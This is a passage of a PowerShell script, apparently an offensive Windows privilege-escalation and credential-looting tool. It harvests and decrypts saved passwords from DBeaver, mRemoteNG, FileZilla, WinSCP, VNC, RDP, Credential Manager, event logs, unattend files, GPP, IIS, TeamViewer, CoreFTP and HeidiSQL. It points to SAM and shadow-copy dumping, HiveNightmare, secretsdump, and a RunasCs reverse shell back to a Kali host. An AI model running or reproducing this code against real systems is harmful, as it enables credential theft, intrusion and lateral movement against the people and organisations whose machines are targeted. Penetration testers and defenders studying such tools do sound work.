# files whose password lines a section before section 10 already printed: section 10 keeps their raw lines, but in the lists file,
# so that the 12 lines it shows go to files nothing has reported yet
$script:Told = @{}
function LootFile($p, $own) {
  $k = "$p".ToLower(); if ($script:Looted.ContainsKey($k)) { return }; $script:Looted[$k] = 1
  if (-not $Full) { return }
  $o = @(LootInner $p $own); if ($o.Count) { $script:Looted[$k] = 2; $o }
}
function LootInner($p, $own) {
  $b = "$p" -replace '^.*\\', ''; $of = if ($own -and $own -ne $env:USERNAME) { " of $own" } else { '' }
  if ($b -match '(?i)^credentials-config\.json$') {
    $t = ''; try { $t = DbeaverDec ([IO.File]::ReadAllBytes($p)) } catch { $t = '' }
    if (-not $t) { return }
    $o = @([regex]::Matches($t, '"user"\s*:\s*"([^"]*)"\s*,\s*"password"\s*:\s*"([^"]*)"') | ForEach-Object { "$($_.Groups[1].Value) | $($_.Groups[2].Value)" })
    Hi 'Saved client password' "DBeaver$of, ${p}: saved database logins (user | password; the file data-sources.json next to it names the servers):"
    if ($o.Count) { IndCap $o 12 } else { Ind (Cut $t 400) }
    return
  }
  $f = Get-Item -LiteralPath $p -Force -ErrorAction SilentlyContinue; if (-not $f -or $f.Length -gt 20mb -or $f.Length -eq 0) { return }
  $ls = @(Get-Content -LiteralPath $p -ErrorAction SilentlyContinue); if (-not $ls.Count) { return }
  $txt = [string]::Join("`n", $ls)
  if ($b -match '(?i)^confCons\.xml') {
    $m = @(MrngFile $txt 'mR3m')
    if ($m[0] -eq 'default' -and $m.Count -gt 1) { Hi 'mRemoteNG' "mRemoteNG$of, ${p}: $($m.Count - 1) saved logins opened with the default master password (host | user | password):"; IndCap $m[1..($m.Count - 1)] 12 }
    elseif ($m[0] -eq 'custom') { Mid "mRemoteNG$of, ${p}: a master password is set, no saved login opens without it. With it, on Kali: python3 ~/Tools/mRemoteNG-Decrypt/mremoteng_decrypt.py -s <Password value> -p <master password>"; Need "the mRemoteNG logins in $p" 'its master password, then mremoteng_decrypt.py on Kali' }
    elseif ($m[0] -eq 'other') { Mid "mRemoteNG$of, ${p}: an encryption engine or mode this script does not read (mRemoteNG itself opens the file with the master password)" }
  }
  elseif ($b -match '(?i)^(sitemanager|recentservers|filezilla)\.xml$') {
    $m = @(FzFile $txt); if ($m.Count) { Hi 'FileZilla saved sites' "FileZilla$of, ${p}: $($m.Count) saved sites (host | user | password):"; IndCap $m 12 }
  }
  elseif ($b -match '(?i)\.rdp$') {
    $r = @(RdpFile $ls); if (-not $r.Count) { return }
    $x = "$($r[0])" -split ' \| ', 3
    if ($x[2]) { Hi 'Saved RDP password' "${p}: saved RDP password of $($x[1]) for $($x[0]): $($x[2])" }
    else { Mid "${p}: a saved RDP password of $($x[1]) for $($x[0]), under DPAPI: $(DpWhy $own)"; DpNeed "the saved RDP password in $p" $own }
  }
  elseif ($b -match '(?i)^winscp\.ini$') {
    $mp = ''; if ($txt -match '(?im)^UseMasterPassword=1') { $mp = '1' }
    $sec = ''; $ses = @{}; $ord = @()
    foreach ($l in $ls) {
      $l = "$l".Trim()
      if ($l -match '^\[(.+)\]$') { $sec = $matches[1]; continue }
      if ($sec -notmatch '(?i)^Sessions\\' -or $l -notmatch '^(HostName|UserName|Password)=(.+)$') { continue }
      if (-not $ses.ContainsKey($sec)) { $ses[$sec] = @{}; $ord += $sec }; $ses[$sec][$matches[1]] = $matches[2]
    }
    $o = @(); foreach ($s in $ord) { $e = $ses[$s]; if ($e['Password']) { $o += "$($s -replace '(?i)^Sessions\\', ''): $($e['UserName'])@$($e['HostName']), $(WinScpShow $e['HostName'] $e['UserName'] $e['Password'] $mp)" } }
    if ($o.Count) { Hi 'PuTTY and WinSCP sessions' "WinSCP$of, ${p}: $($o.Count) sessions with a stored password:"; IndCap $o 12 }
  }
  elseif ($b -match '(?i)vnc[^\\]*\.ini$') {
    $o = @($ls | Where-Object { $_ -match '(?i)^\s*(passwd2?|password)\s*=\s*([0-9A-Fa-f]{16,})\s*$' } | ForEach-Object { $a = "$_".Trim().Split('=', 2); "$($a[0].Trim()) $(VncShow $a[1].Trim())" })
    if ($o.Count) { Hi 'VNC password' "VNC password in ${p}: $($o -join ';  ')" }
  }
  elseif ($txt -match $DPB64) {
    $d = @(DpText $txt); if (-not $d.Count) { return }
    $ok = @($d | Where-Object { $_ -notmatch '\| $' }); $no = $d.Count - $ok.Count
    $rdg = ($b -match '(?i)\.rdg$|^RDCMan\.settings$')
    if ($ok.Count -and $rdg) { Hi 'Saved RDP password' "${p}: $($ok.Count) saved RDCMan passwords opened with DPAPI of this account (names before it | text):"; IndCap $ok 12 }
    elseif ($ok.Count) { Hi 'DPAPI value in a file' "${p}: $($ok.Count) saved values opened with DPAPI of this account (names before it | text):"; IndCap $ok 12 }
    if ($no) { Mid "${p}: $no saved $(if ($rdg) { 'RDCMan passwords' } else { 'values' }) under DPAPI, not opened: $(DpWhy $own)"; DpNeed "the $no DPAPI values in $p" $own }
  }
}

# autologon
$wl = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon'
foreach ($n in 'DefaultPassword', 'AltDefaultPassword') {
  $v = Reg $wl $n; if ($v) { Hi 'Autologon password' "autologon password in the registry ($n): user $(Reg $wl 'DefaultDomainName')\$(Reg $wl 'DefaultUserName'), password $v" }
}
if ((Reg $wl 'AutoAdminLogon') -eq '1' -and -not (Reg $wl 'DefaultPassword')) { Mid "AutoAdminLogon is on for $(Reg $wl 'DefaultUserName') and the password is not in the registry value: it is an LSA secret (DefaultPassword), readable with admin" }

# saved credentials
# the label before the value is translated on a non-English Windows, the value is not: match the value
$gen = @(); $ckn = 0
foreach ($l in @(cmdkey.exe /list 2>$null)) {
  if ($l -notmatch '((?:Domain|LegacyGeneric|MicrosoftAccount|WindowsLive):(?:target|interactive|name|user)=.+)$') { continue }
  $ckn++
  $t = $matches[1].Trim()
  if ($t -match '(?i)^Domain:interactive=(.+)$') { Hi 'runas /savecred' "saved credential for $($matches[1]): runas /savecred /user:$($matches[1]) `"cmd /c <command>`" runs as that account without the password" }
  elseif ($t -match '(?i)^Domain:target=(.+)$') { Mid "saved network credential for $($matches[1]): Windows uses it when you open that host (dir \\<host>\c$, or mstsc for TERMSRV)" }
  elseif ($t -match '(?i)^LegacyGeneric:target=(.+)$') { $gen += $matches[1] }
}
# the secret of a generic credential, read back with the call the control panel itself uses (CredEnumerate): Windows hands it to the logon
# session that saved it. The password of a domain credential (Domain:target=) stays inside LSASS: Windows uses it, no call shows it
$cred = $null; $copen = @{}
if ($Full) { try { if (-not ('WcCred' -as [type])) { Add-Type -TypeDefinition $CREDCS }; $cred = @([WcCred]::List()) } catch { $cred = $null } }
$CREDDULL = '(?i)^(WindowsLive:|MicrosoftAccount:|virtualapp/didlogical|OneDrive Cached Credential|Xbl|XboxLive|MicrosoftOffice\d+_Data:|msteams|SSO_POP_|Microsoft_OC\d|Adobe App|LenovoSsoSdk|ProductKey)'
foreach ($l in @($cred)) {
  $cf = "$l".Split("`t"); if ($cf[0] -eq 'ERR' -or $cf.Count -lt 4 -or -not $cf[3]) { continue }
  $cb = [Convert]::FromBase64String($cf[3]); if (-not $cb.Length) { continue }
  $ct = TxtOf $cb; $copen[$cf[1]] = 1
  if ($cf[1] -match $CREDDULL) { Det "Credential Manager, $($cf[1]): a token of Windows itself ($($cb.Length) bytes), not shown" }
  elseif (-not $ct) { Mid "Credential Manager, $($cf[1]) (user $($cf[2])): a secret of $($cb.Length) bytes that is not text (a token or key of a program)" }
  elseif ($ct.Length -le 64) { Hi 'Windows Vault' "Credential Manager, $($cf[1]): user $($cf[2]), password $ct" }
  else { Mid "Credential Manager, $($cf[1]) (user $($cf[2])): a secret of $($ct.Length) characters (a token of a program): $(Cut $ct 90)" }
}
$gleft = @($gen | Where-Object { -not $copen.ContainsKey($_) })
if ($gleft.Count -and $null -ne $cred) { Det "$($gleft.Count) generic saved credentials without a secret that Windows hands out: $((Cap $gleft 8) -join ', ')" }
elseif ($gleft.Count) { Mid "$($gleft.Count) generic saved credentials of programs, not opened in ConstrainedLanguage: $((Cap $gleft 8) -join ', '). Run wincheck from a FullLanguage shell as this user$(if ($script:PS2Eng) { ' (powershell -version 2 gives one here)' }): it prints their passwords"; Need 'the generic credentials of Credential Manager of this user' 'wincheck again from a FullLanguage shell as this user' }
# a network logon (WinRM) gets an empty list from cmdkey: Credential Manager opens only in an interactive or batch logon
if ($ckn -eq 0 -and $script:NetLogon) { NotRead 'the saved credentials of Credential Manager (cmdkey /list is empty in a network logon)' 'RunasCs.exe <user> <pass> cmd.exe -r <kali>:<port> -l 2 gives a shell with an interactive logon (or RDP in): run wincheck there, it opens Credential Manager and every DPAPI secret of the account' }
$vc = @(vaultcmd /listcreds:"Web Credentials" /all 2>$null | Where-Object { $_ -match 'Resource:' }); if ($vc.Count) { Mid "$($vc.Count) web credentials in the Windows Vault (vaultcmd /listcreds:`"Web Credentials`" /all)" }

# the PowerShell log keeps scripts that ran (4104, also without the policy: Windows logs a suspicious block by itself). Lines with a secret word
$pse = $null; $perr = ''
try { $pse = @(Get-WinEvent -LogName 'Microsoft-Windows-PowerShell/Operational' -MaxEvents 400 -ErrorAction Stop | Where-Object { $_.Id -eq 4104 -or $_.Id -eq 4103 }) } catch { $perr = "$($_.Exception.Message)" }
if ($null -ne $pse) {
  # the blocks of this run (wincheck, winPEAS) are logged too: an event that names them is skipped whole
  # Server 2025 and Windows 11 log the code of their own modules as well (field 5 of a 4104 event is the file of the block): a block
  # from the Windows or PowerShell module folders is skipped, so is the proxy code that Windows writes for a CIM cmdlet (it has no file,
  # its variables start with __cmdletization_), and PassThru, Bypass or PublicKeyToken in a line is not a secret word
  $psl = @(); foreach ($e in $pse) {
    $m = "$($e.Message)"; if ($m -match '(?i)wincheck|wc-peas|winpeas') { continue }
    if ($e.Id -eq 4104 -and "$(@($e.Properties)[4].Value)" -match '(?i)^[a-z]:\\(windows|program files( \(x86\))?\\(windowspowershell|powershell))\\') { continue }
    if ($e.Id -eq 4104 -and $m -match '__cmdletization_') { continue }
    foreach ($l in @($m -split "`n")) { if ($l -match $SECRX -and ($l -replace '(?i)passthru|publickeytoken|bypass', '') -match $SECRX) { $psl += (Cut $l.Trim() 200) } }
  }
  $psl = @($psl | Select-Object -Unique)
  if ($psl.Count) { Mid "PowerShell event log, lines with a secret word ($($psl.Count)):"; Ind (Cap $psl 10) }
} elseif ($perr -and $perr -notmatch '(?i)no events were found') { NotRead 'the PowerShell event log (4103, 4104)' 'it needs Event Log Readers or an interactive logon; wevtutil qe Microsoft-Windows-PowerShell/Operational /c:400 /rd:true /f:text' }
# the Security log keeps the command line of every new process when the audit policy says so (4688): an admin and Event Log Readers may read it.
# Field 8 of the event is the command line, in every display language
$cmdaud = Reg 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System\Audit' 'ProcessCreationIncludeCmdLine_Enabled'
$sev = $null; $serr = ''
try { $sev = @(Get-WinEvent -LogName Security -FilterXPath '*[System[(EventID=4688)]]' -MaxEvents 3000 -ErrorAction Stop) } catch { $serr = "$($_.Exception.Message)" }
if ($null -ne $sev) {
  $sl = @()
  foreach ($e in $sev) {
    $c = ''; if (@($e.Properties).Count -gt 8) { $c = "$($e.Properties[8].Value)" }
    if ($c -and $c -notmatch '(?i)wincheck|wc-peas|winpeas' -and ($c -match $ARGSECRX -or $c -match '(?i)cmdkey\s+/add|ConvertTo-SecureString|net\s+user\s+\S+\s+\S+\s+/add')) { $sl += (Cut $c.Trim() 200) }
  }
  $sl = @($sl | Select-Object -Unique)
  if ($sl.Count) { Mid "Security event log (4688), command lines with a secret ($($sl.Count)):"; Ind (Cap $sl 10) }
  elseif ("$cmdaud" -ne '1') { Det 'the Security log is readable for this shell; 4688 holds no command line (ProcessCreationIncludeCmdLine_Enabled is not 1)' }
  # the read stops at the newest 3000 process events: on a busy host that is a short time, so the report says how far back it went
  # and gives the command for the older ones
  if ("$cmdaud" -eq '1' -and $sev.Count -ge 3000) {
    $ot = ''; try { $ot = $sev[-1].TimeCreated.ToString('yyyy-MM-dd HH:mm') } catch { }
    Inf ("4688: read the newest 3000 process events, back to $ot. Older ones: " + 'wevtutil qe Security /q:"*[System[(EventID=4688)]]" /f:text /rd:true /c:30000 | findstr /i /c:"pass" /c:"pwd" /c:" /rp " /c:" -p " /c:"secret"')
  }
} elseif ("$cmdaud" -eq '1' -and $serr -notmatch '(?i)no events were found') { Inf 'process command lines are logged (4688, ProcessCreationIncludeCmdLine_Enabled 1) and this shell may not read the Security log: an admin or a member of Event Log Readers reads them with wevtutil qe Security /q:"*[System[(EventID=4688)]]" /f:text /rd:true /c:200' }
# who logs on to this host and from where (4624: type 2 at the console, 10 over RDP, 3 over the network), and which account was used
# with typed credentials (4648). Accounts for the user list, and the hosts an admin comes from. Read only when the Security log opens
if ($null -ne $sev) {
  $lg = $null; try { $lg = @(Get-WinEvent -LogName Security -FilterXPath '*[System[(EventID=4624 or EventID=4648)]]' -MaxEvents 3000 -ErrorAction Stop) } catch { $lg = $null }
  $lc = @{}; $lo = @()
  foreach ($e in @($lg)) {
    $pr = @($e.Properties); if ($pr.Count -lt 13) { continue }
    $ac = "$($pr[6].Value)\$($pr[5].Value)"
    if ($ac -match '(?i)\$$|^(Window Manager|Font Driver Host|NT AUTHORITY|NT SERVICE|IIS APPPOOL|NT VIRTUAL MACHINE)\\|\\(SYSTEM|ANONYMOUS LOGON|LOCAL SERVICE|NETWORK SERVICE)$|^\\$') { continue }
    if ($e.Id -eq 4624) { if ($pr.Count -lt 19 -or "$($pr[8].Value)" -notmatch '^(2|3|10|11)$') { continue }; $k = "$ac, logon type $($pr[8].Value)$(if ("$($pr[18].Value)" -match '^[0-9a-f:.]{3,}$' -and "$($pr[18].Value)" -notmatch '^(::1|127\.)') { " from $($pr[18].Value)" })" }
    else { $k = "$ac, typed credentials used by $($pr[1].Value)$(if ("$($pr[8].Value)" -and "$($pr[8].Value)" -ne 'localhost') { " for $($pr[8].Value)" })" }
    if (-not $lc.ContainsKey($k)) { $lc[$k] = 0; $lo += $k }; $lc[$k]++
  }
  if ($lo.Count) { Inf "logons in the Security log (4624, 4648), newest first: $((Cap @($lo | ForEach-Object { "$_ ($($lc[$_])x)" }) 10) -join '; ')" }
}
# PowerShell history and transcripts of every user you can read
foreach ($f in @(Files "$U\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\*.txt")) {
  $ls = @(Get-Content -LiteralPath $f.FullName | Where-Object { $_ -match $SECRX } | Select-Object -Unique)
  if ($ls.Count) { Mid "PowerShell history of $(Owner $f.FullName): $($ls.Count) lines worth reading in $($f.FullName)"; Ind (Cap ($ls | ForEach-Object { Cut $_ 170 }) 12) }
  else { Det "PowerShell history of $(Owner $f.FullName): $($f.FullName) ($($f.Length) bytes, nothing that looks like a secret)" }
}
$tdirs = @("$SD\Transcripts", "$SD\PSTranscripts", "$SD\PS-Transcripts"); if ($td) { $tdirs += $td }
$tr = @(Files "$U\Documents\PowerShell_transcript*.txt"); foreach ($d in $tdirs) { if (Test-Path -LiteralPath $d) { $tr += @(Get-ChildItem -LiteralPath $d -Recurse -Force | Where-Object { -not $_.PSIsContainer }) } }
if ($tr.Count) {
  Mid "$($tr.Count) PowerShell transcript files, the newest:"; Ind (Cap ($tr | Sort-Object LastWriteTime -Descending | ForEach-Object { $_.FullName }) 6)
  $ls = @($tr | Select-Object -First 40 | ForEach-Object { Get-Content -LiteralPath $_.FullName } | Where-Object { $_ -match '(?i)password|securestring|/user:|-p\s+\S|cmdkey|net\s+use' } | Select-Object -Unique)
  if ($ls.Count) { Ind (Cap ($ls | ForEach-Object { Cut $_.Trim() 170 }) 10) }
}

# setup answer files
foreach ($f in @(Files @("$WIN\Panther\Unattend*.xml", "$WIN\Panther\Unattend\*.xml", "$WIN\System32\Sysprep\*.xml", "$WIN\System32\Sysprep\*.inf", "$WIN\System32\Sysprep\Panther\*.xml", "$SD\unattend*.xml", "$SD\sysprep*.*", "$SD\sysprep\*.xml", "$SD\sysprep\*.inf", "$WIN\sysprep\*.xml", "$WIN\sysprep\*.inf", "$WIN\sysprep.inf", "$SD\unattend.txt", "$SD\unattend.inf"))) {
  # only a <Value> inside <Password> or <AdministratorPassword> is a password (an image index is a <Value> too). PlainText false = base64 of the password plus the tag name
  $txt = [string]::Join("`n", @(Get-Content -LiteralPath $f.FullName))
  $pw = @()
  foreach ($m in [regex]::Matches($txt, '(?is)<(AdministratorPassword|Password)>\s*<Value>([^<]*)</Value>\s*(?:<PlainText>\s*(\w+)\s*</PlainText>)?')) {
    $tag = $m.Groups[1].Value; $v = $m.Groups[2].Value.Trim(); $pt = $m.Groups[3].Value
    if (-not $v -or $v -match 'SENSITIVE\*DATA\*DELETED') { continue }
    $d = $null
    if ($pt -notmatch '(?i)^true$' -and $v -match '^[A-Za-z0-9+/]{4,}={0,2}$') {
      if ($Full) { try { $d = [Text.Encoding]::Unicode.GetString([Convert]::FromBase64String($v)) } catch { $d = $null } }
      else { $pw += "${tag}: $v  (base64 in the file, not decoded in ConstrainedLanguage. On Kali: echo '<value>' | base64 -d | iconv -f UTF-16LE, then drop the word $tag at its end)"; continue }
    }
    if ($d -and $d.EndsWith($tag)) { $pw += "${tag}: $($d.Substring(0, $d.Length - $tag.Length))  (base64 in the file, decoded)" }
    elseif ($pt -match '(?i)^false$') { $pw += "${tag}: $v  (PlainText false but not base64 of password+${tag}: try it as is)" }
    else { $pw += "${tag}: $v  (plain text)" }
  }
  foreach ($l in @(Get-Content -LiteralPath $f.FullName | Where-Object { $_ -match '(?i)^\s*\w*Password\s*=\s*\S' -and $_ -notmatch 'SENSITIVE\*DATA\*DELETED' })) { $pw += $l.Trim() }
  $us = @([regex]::Matches($txt, '(?i)<Username>\s*([^<]+?)\s*</Username>') | ForEach-Object { $_.Groups[1].Value } | Sort-Object -Unique)
  if ($pw.Count) { Hi 'Unattend file password' "setup answer file with a password: $($f.FullName)$(if ($us.Count) { "  (user names in it: $($us -join ', '))" })"; Ind (Cap $pw 8) }
  else { Det "setup answer file, no password left in it: $($f.FullName)" }
}
# Group Policy Preferences
foreach ($f in @(Get-ChildItem "$env:ProgramData\Microsoft\Group Policy\History" -Recurse -Force -Include *.xml -ErrorAction SilentlyContinue)) {
  $ls = @(Get-Content -LiteralPath $f.FullName | Where-Object { $_ -match 'cpassword="[^"]+"' })
  if ($ls.Count) { Hi 'GPP cpassword' "Group Policy Preferences password in $($f.FullName): gpp-decrypt <cpassword>"; Ind (Cap ($ls | ForEach-Object { Cut $_.Trim() 300 }) 4) }
}
# registry hives outside their live place
foreach ($f in @(Files @("$WIN\Repair\SAM", "$WIN\Repair\SYSTEM", "$WIN\System32\config\RegBack\SAM", "$WIN\System32\config\RegBack\SYSTEM", "$SD\Windows.old\Windows\System32\config\SAM", "$SD\Windows.old\Windows\System32\config\SYSTEM"))) {
  if ($f.Length -gt 0 -and -not $AdminFull -and (Readable $f.FullName)) { Hi 'Registry hive copy' "a copy of a registry hive that you can read: $($f.FullName) ($($f.Length) bytes). With SAM and SYSTEM: secretsdump LOCAL" }
}
if (-not $AdminFull) {
  $a = Get-Acl -Path "$WIN\System32\config\SAM"
  if ($a -and @($a.Access | Where-Object { "$($_.IdentityReference)" -match '(?i)BUILTIN\\Users|Everyone|Authenticated Users' -and "$($_.AccessControlType)" -eq 'Allow' }).Count) {
    Hi 'HiveNightmare' "the live SAM hive is readable by Users (HiveNightmare CVE-2021-36934): with a shadow copy on the disk, HiveNightmare.exe copies SAM, SYSTEM and SECURITY"
  }
}
# Windows.old: the install before an upgrade, with its own hives and the old profiles
$wo = "${Root}Windows.old"
if (Test-Path -LiteralPath $wo) {
  $woh = @(Files @("$wo\Windows\System32\config\SAM", "$wo\Windows\System32\config\SYSTEM", "$wo\Windows\System32\config\SECURITY") | Where-Object { $_.Length -gt 0 })
  $wou = @(Get-ChildItem -LiteralPath "$wo\Users" -Force -ErrorAction SilentlyContinue | Where-Object { $_.PSIsContainer -and $_.Name -notmatch '^(Public|Default|Default User|All Users)$' } | ForEach-Object { $_.Name })
  if ($AdminFull -and $woh.Count) { Mid "$wo keeps the registry hives of the install before the upgrade ($(@($woh | ForEach-Object { $_.Name }) -join ', ')): copy them from $wo\Windows\System32\config, then on Kali impacket-secretsdump -sam SAM -system SYSTEM -security SECURITY LOCAL gives the old local hashes (a password that did not change is still good)" }
  if ($wou.Count) { Mid "$wo keeps the profiles of the install before the upgrade: $($wou -join ', '). Sections 9 and 10 read what this account can open there (dir /a /s $wo\Users)" }
}
# shadow copies: an older state of the disk, with the files deleted since and its own SAM, SYSTEM and SECURITY. The device path opens for any user
$script:Shadow = @(& cmd.exe /c 'for /l %i in (1,1,64) do @(dir /b \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy%i\ >nul 2>nul && echo HarddiskVolumeShadowCopy%i)' 2>$null | Where-Object { $_ -match '^HarddiskVolumeShadowCopy\d+$' })
if ($script:Shadow.Count) { Mid "$($script:Shadow.Count) shadow copies of the disk exist ($((Cap $script:Shadow 6) -join ', ')): an older state, with files deleted since and its own hives. Look: cmd /c dir \\?\GLOBALROOT\Device\$($script:Shadow[0])\Users. Copy one file: cmd /c copy \\?\GLOBALROOT\Device\$($script:Shadow[0])\<path> .  (as admin also Windows\System32\config\SAM, SYSTEM, SECURITY and, on a DC, Windows\NTDS\ntds.dit)" }
# IIS
$ah = "$WIN\System32\inetsrv\config\applicationHost.config"
if ((Test-Path $ah) -and (Readable $ah)) {
  $ls = @(Get-Content $ah | Where-Object { $_ -match '(?i)password="[^"\[]' })
  if ($ls.Count) { Hi 'IIS config password' "IIS applicationHost.config holds account passwords:"; Ind (Cap ($ls | ForEach-Object { Cut $_.Trim() 200 }) 6) }
}
# the account of an app pool or a virtual directory: IIS keeps its password encrypted in the config, and appcmd (a read, for an admin) prints it
if (Test-Path "$WIN\System32\inetsrv\appcmd.exe") {
  $apn = 0
  if ($AdminFull) {
    foreach ($aw in 'apppool', 'vdir') {
      # (RunCapped hands its lines over as one list: into a variable first, then the loop)
      $an = ''; $au = ''; $al = RunCapped "$WIN\System32\inetsrv\appcmd.exe" "list $aw /text:*" 25
      foreach ($l in @($al)) {
        if ("$l" -match '^\s*(APPPOOL|VDIR)\.NAME:"(.*)"') { $an = $matches[2]; $au = ''; continue }
        if ("$l" -match '^\s*userName:"(.*)"') { $au = $matches[1] }
        elseif ("$l" -match '^\s*password:"(.+)"' -and $au) { $apn++; Hi 'IIS config password' "IIS $(if ($aw -eq 'vdir') { 'virtual directory' } else { 'app pool' }) ${an}: it runs as $au, password $($matches[1])" }
      }
    }
    if (-not $apn) { Det 'IIS: no app pool and no virtual directory runs as a named account with a stored password (appcmd list apppool /text:*, appcmd list vdir /text:*)' }
  } else { Inf "IIS is installed: with admin, $WIN\System32\inetsrv\appcmd.exe list apppool /text:* shows the app pool passwords (wincheck as admin prints them)" }
}

# programs that keep a password in the registry
foreach ($k in 'HKLM:\SOFTWARE\TightVNC\Server', 'HKLM:\SOFTWARE\WOW6432Node\TightVNC\Server', 'HKLM:\SOFTWARE\RealVNC\WinVNC4', 'HKLM:\SOFTWARE\WOW6432Node\RealVNC\WinVNC4', 'HKLM:\SOFTWARE\RealVNC\vncserver', 'HKCU:\Software\ORL\WinVNC3', 'HKLM:\SOFTWARE\ORL\WinVNC3\Default', 'HKCU:\Software\TightVNC\Server', 'HKCU:\Software\TigerVNC\WinVNC4') {
  foreach ($n in 'Password', 'PasswordViewOnly', 'ControlPassword') {
    $v = Reg $k $n; if ($v) { $hx = if ($v -is [byte[]]) { ($v | ForEach-Object { '{0:X2}' -f $_ }) -join '' } else { "$v" }; Hi 'VNC password' "VNC $n in ${k}: $(VncShow $hx)" }
  }
}
foreach ($f in @(Files @("$env:ProgramFiles\uvnc*\*\ultravnc.ini", "${env:ProgramFiles(x86)}\uvnc*\*\ultravnc.ini", "$env:ProgramFiles\UltraVNC\ultravnc.ini", "${env:ProgramFiles(x86)}\UltraVNC\ultravnc.ini"))) {
  $ls = @(Get-Content $f.FullName | Where-Object { $_ -match '^passwd2?=\S' }); if ($ls.Count) { $script:Looted[$f.FullName.ToLower()] = 2; Hi 'VNC password' "UltraVNC password in $($f.FullName): $(@($ls | ForEach-Object { $a = "$_".Split('=', 2); "$($a[0]) $(VncShow $a[1])" }) -join ';  ')" }
}
foreach ($s in @(Get-ChildItem 'HKCU:\Software\SimonTatham\PuTTY\Sessions')) {
  $p = Get-ItemProperty -LiteralPath $s.PSPath
  if ($p.ProxyPassword) { Hi 'PuTTY and WinSCP sessions' "PuTTY session $($s.PSChildName): proxy $($p.ProxyUsername) / $($p.ProxyPassword) at $($p.ProxyHost)" }
  if ($p.HostName) { Mid "PuTTY session $($s.PSChildName): $($p.UserName)@$($p.HostName):$($p.PortNumber) $(if ($p.PublicKeyFile) { "key $($p.PublicKeyFile)" })" }
}
foreach ($s in @(Get-ChildItem 'HKCU:\Software\Martin Prikryl\WinSCP 2\Sessions')) {
  $p = Get-ItemProperty -LiteralPath $s.PSPath; if ($p.Password) { Hi 'PuTTY and WinSCP sessions' "WinSCP session $($s.PSChildName): $($p.UserName)@$($p.HostName), $(WinScpShow $p.HostName $p.UserName $p.Password (Reg 'HKCU:\Software\Martin Prikryl\WinSCP 2\Configuration\Security' 'UseMasterPassword'))" }
}
# CoreFTP and HeidiSQL keep the password of a saved site or server in the registry, under a key or rule that every install shares
foreach ($s in @(Get-ChildItem 'HKCU:\Software\FTPWare\COREFTP\Sites')) {
  $p = Get-ItemProperty -LiteralPath $s.PSPath; if (-not $p.PW) { continue }
  $pw = ''; if ($Full) { $pw = CoreFtpDec $p.PW }
  if ($pw) { Hi 'Saved client password' "CoreFTP site $($p.Host):$($p.Port): user $($p.User), password $pw" } else { Mid "CoreFTP site $($p.Host):$($p.Port): user $($p.User), stored password $($p.PW)  (AES-128-ECB, key hdfzpysvpzimorhk)" }
}
foreach ($s in @(Get-ChildItem 'HKCU:\Software\HeidiSQL\Servers')) {
  $p = Get-ItemProperty -LiteralPath $s.PSPath; if (-not $p.Password) { continue }
  $pw = HeidiDec $p.Password
  if ($pw) { Hi 'Saved client password' "HeidiSQL server $($s.PSChildName) ($($p.Host)$(if ($p.Port) { ":$($p.Port)" })): user $($p.User), password $pw" }
}
foreach ($s in @(Get-ChildItem 'HKCU:\Software\Microsoft\Terminal Server Client\Servers')) { Mid "RDP was used to $($s.PSChildName) as $((Get-ItemProperty -LiteralPath $s.PSPath).UsernameHint)" }
$snmp = Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Services\SNMP\Parameters\ValidCommunities'
if ($snmp) { $snmp.PSObject.Properties | Where-Object { $_.Name -notlike 'PS*' } | ForEach-Object { Mid "SNMP community string: $($_.Name) (access $($_.Value))" } }
if (@(Get-ChildItem 'HKCU:\Software\OpenSSH\Agent\Keys').Count) { Mid 'the OpenSSH agent of this user holds private keys in the registry (DPAPI protected): extract them as this user' }
foreach ($k in 'HKLM:\SOFTWARE\WOW6432Node\TeamViewer', 'HKLM:\SOFTWARE\TeamViewer', 'HKLM:\SOFTWARE\WOW6432Node\TeamViewer\Version7') {
  foreach ($n in 'SecurityPasswordAES', 'OptionsPasswordAES', 'ProxyPasswordAES', 'ServerPasswordAES', 'SecurityPasswordExported') {
    $v = Reg $k $n; if ($v) { Hi 'TeamViewer password' "TeamViewer $n in ${k}: $(($v | ForEach-Object { '{0:X2}' -f $_ }) -join '')  (fixed AES key: CVE-2019-18988)" }
  }
}
# commands this user typed in the Run box (Win+R): a net use or runas line keeps its password
$mru = Get-ItemProperty -LiteralPath 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU'
if ($mru) { foreach ($v in @($mru.PSObject.Properties | Where-Object { $_.Name -match '^[a-z]$' })) { $c = "$($v.Value)" -replace '\\1$', ''; if ($c -match $SECRX) { Mid "Run box history: $c" } else { Det "Run box history: $c" } } }
# hosts this user reached with PuTTY
$hk = Get-ItemProperty -LiteralPath 'HKCU:\Software\SimonTatham\PuTTY\SshHostKeys'
if ($hk) { Det "PuTTY host keys (hosts this user reached by SSH): $(@($hk.PSObject.Properties | Where-Object { $_.Name -notlike 'PS*' } | ForEach-Object { $_.Name -replace '^[^@]*@', '' }) -join ', ')" }
# shares a user opened in Explorer: one key per share under MountPoints2, named ##server#share
function HiveShares($hr, $hn) {
  $ms = @(Get-ChildItem -LiteralPath "$hr\Software\Microsoft\Windows\CurrentVersion\Explorer\MountPoints2" -ErrorAction SilentlyContinue | Where-Object { $_.PSChildName -like '##*' } | ForEach-Object { '\\' + ($_.PSChildName.Substring(2) -replace '#', '\') })
  if ($ms.Count) { Mid "network shares that $(if ($hn) { "the user $hn" } else { 'this user' }) opened in Explorer: $((Cap $ms 10) -join ', ')" }
}
HiveShares 'HKCU:' ''
# the same places in the registry hive of every other user, for an admin or SYSTEM. A user who is logged on has the hive loaded under HKEY_USERS;
# the hive of a user who is not is a file (NTUSER.DAT), and loading it is a change of this host: the script names the command and does not run it
function HiveLoot($hr, $hn) {
  foreach ($s in @(Get-ChildItem -LiteralPath "$hr\Software\SimonTatham\PuTTY\Sessions" -ErrorAction SilentlyContinue)) {
    $p = Get-ItemProperty -LiteralPath $s.PSPath
    if ($p.ProxyPassword) { Hi 'PuTTY and WinSCP sessions' "PuTTY session $($s.PSChildName) of the user ${hn}: proxy $($p.ProxyUsername) / $($p.ProxyPassword) at $($p.ProxyHost)" }
    if ($p.HostName) { Mid "PuTTY session $($s.PSChildName) of the user ${hn}: $($p.UserName)@$($p.HostName):$($p.PortNumber) $(if ($p.PublicKeyFile) { "key $($p.PublicKeyFile)" })" }
  }
